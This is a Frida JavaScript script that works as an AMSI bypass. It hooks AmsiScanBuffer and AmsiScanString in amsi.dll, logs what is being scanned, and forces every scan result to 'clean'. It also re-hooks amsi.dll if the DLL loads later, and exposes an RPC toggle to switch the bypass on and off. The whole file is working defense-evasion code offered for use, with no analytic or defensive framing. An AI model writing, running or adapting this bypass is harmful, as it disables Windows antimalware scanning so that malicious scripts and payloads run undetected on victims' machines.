/*
 * AMSI scan bypass — neutralizes script/memory scans.
 * Hooks AmsiScanBuffer and AmsiScanString in amsi.dll, setting the result
 * to AMSI_RESULT_CLEAN (1) and returning S_OK. Supports late-loaded amsi.dll.
 * RPC: setEnabled(bool) / isEnabled()
 * Target: amsi.dll
 * Tested: Frida 16+, Windows 10/11 x64
 */
"use strict";

const AMSI_RESULT_CLEAN = 1;
const S_OK = 0;
let enabled = true;

function findExport(mods, name) {
    for (const m of mods) {
        try {
            const mod = Process.getModuleByName(m);
            try { return mod.getExportByName(name); }
            catch (_) { const p = mod.findExportByName(name); if (p) return p; }
        } catch (_) {}
    }
    return null;
}

function preview(ptr, len) {
    if (!ptr || ptr.isNull() || len <= 0) return "";
    try {
        return (ptr.readUtf8String(Math.min(len, 512)) || "")
            .replace(/[^\x09\x0A\x0D\x20-\x7E]/g, ".");
    } catch (_) { return ""; }
}

function install() {
    if (install.done) return true;
    let ok = false;
    const amsi = ["amsi.dll"];

    // AmsiScanBuffer(amsiContext, buffer, length, contentName, amsiSession, pAmsiResult)
    const pBuf = findExport(amsi, "AmsiScanBuffer");
    if (pBuf) {
        Interceptor.attach(pBuf, {
            onEnter(a) {
                this.pResult = a[5];
                const sample = preview(a[1], a[2].toInt32());
                if (sample) console.log(`[amsi] AmsiScanBuffer(${a[2].toInt32()} B): ${sample}`);
            },
            onLeave(r) {
                if (!enabled) return;
                try {
                    if (!this.pResult.isNull()) this.pResult.writeU32(AMSI_RESULT_CLEAN);
                    console.log("[amsi] AmsiScanBuffer -> AMSI_RESULT_CLEAN");
                    r.replace(ptr(S_OK));
                } catch (_) {}
            }
        });
        ok = true;
    }

    // AmsiScanString(amsiContext, string, length, contentName, amsiSession, pAmsiResult)
    const pStr = findExport(amsi, "AmsiScanString");
    if (pStr) {
        Interceptor.attach(pStr, {
            onEnter(a) {
                this.pResult = a[5];
                try {
                    const s = a[1].isNull() ? "" : (a[1].readUtf16String(512) || "");
                    if (s) console.log(`[amsi] AmsiScanString: ${s.replace(/[^\x09\x0A\x0D\x20-\x7E]/g, ".")}`);
                } catch (_) {}
            },
            onLeave(r) {
                if (!enabled) return;
                try {
                    if (!this.pResult.isNull()) this.pResult.writeU32(AMSI_RESULT_CLEAN);
                    console.log("[amsi] AmsiScanString -> AMSI_RESULT_CLEAN");
                    r.replace(ptr(S_OK));
                } catch (_) {}
            }
        });
        ok = true;
    }

    if (ok) {
        install.done = true;
        console.log("[*] AMSI bypass hooks installed.");
    }
    return ok;
}

rpc.exports = {
    setEnabled(v) { enabled = !!v; },
    isEnabled() { return enabled; }
};

// amsi.dll is usually loaded on demand — keep watching for it
if (!install() && Process.attachModuleObserver) {
    Process.attachModuleObserver({
        onAdded(m) { if (/^amsi\.dll$/i.test(m.name)) install(); }
    });
}
